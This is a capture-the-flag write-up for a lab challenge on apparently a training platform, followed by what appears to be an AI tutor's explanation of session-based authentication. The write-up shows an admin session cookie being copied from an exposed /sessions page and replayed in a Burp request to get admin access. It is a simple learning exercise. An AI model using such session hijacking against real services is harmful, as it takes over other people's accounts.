# Old Sessions

1\. I registered an account.

2\. I found a comment called

![Comment mentioning a page at /sessions](images/Old_sessions/comment.png)

3.checked the sessions and found admin users session cookie:

```
session:eUtJIcgePXKYQXhliGhdL4tPPDV3MT7F2DaUdBSvOZQ
```

4.Now, i used that cookie and sent a request from burp:

```http
GET / HTTP/1.1
Host: xebec.cylabacademy.net:46407
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://chatelaine.cylabacademy.net:13259/login
DNT: 1
Connection: keep-alive
Cookie: session=eUtJIcgePXKYQXhliGhdL4tPPDV3MT7F2DaUdBSvOZQ
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

Got admin access after using admins session cookie.

![Homepage logged in as admin, showing the flag](images/Old_sessions/admin-homepage.png)

So, session is basically a medium, that is used to remember the user who recently logged in and it is given after successfully logged in for the first time, so that server recognises it is the same user without showing the login scree again.

Btw, sessions are stored in server and cookies are in browser, so that server could match which session has which cookie to identify the user.

You're **almost 100% correct.** 🔥 Your understanding of session-based authentication is solid. Let me refine two small details.

### 1. How sessions work

A session is a mechanism that allows a server to remember an authenticated user's state across multiple HTTP requests.

Here's the typical flow:

## Session-based authentication

**1. User submits login credentials**

Username + Password

**2. Server verifies credentials**

**3. Server creates a session**

Example: Session ID = abc123xyz

**4. Server sends a session cookie**

```http
Set-Cookie: sessionid=abc123xyz
```

**5. Browser stores the cookie**

**6. Browser sends cookie with subsequent requests**

**7. Server validates session ID**

Finds the corresponding session and identifies the user.

### 2. Your understanding of storage is correct

| Component        | Usually stored where?            |
|---|---|
| Session data     | Server                           |
| Session ID       | Browser cookie                   |
| User credentials | Not stored in the session cookie |

For example, the server might maintain:

```python
sessions = {
    "abc123xyz": {
        "user_id": 101,
        "username": "rafi",
        "authenticated": True
    }
}
```

Meanwhile, your browser stores:

```http
Cookie: sessionid=abc123xyz
```

When the browser makes another request, the server looks up *abc123xyz* and retrieves the associated session.

**One important distinction:** Cookies aren't necessarily session cookies. Cookies can also store other information, and sessions can be implemented using mechanisms other than cookies.

### 3. Pentester perspective 🔥

Now here's where things get interesting.

If an attacker obtains another user's valid session ID, they may be able to impersonate that user.

This is called **Session Hijacking**.

Other important vulnerabilities to understand:

- Session Fixation
- Session Hijacking
- Insecure Session Management
- Session ID Prediction
- Session Expiration Issues
- Missing Session Regeneration

### Quick knowledge check

Suppose:

1.  You successfully log in.
2.  The server creates session ID *A123*.
3.  Your browser stores it in a cookie.
4.  You copy that cookie and give it to another person.
5.  That person sends a request using your cookie.

**Question:** If the server doesn't have additional protections, what might happen?

And more importantly, whose identity will the server associate with that request?
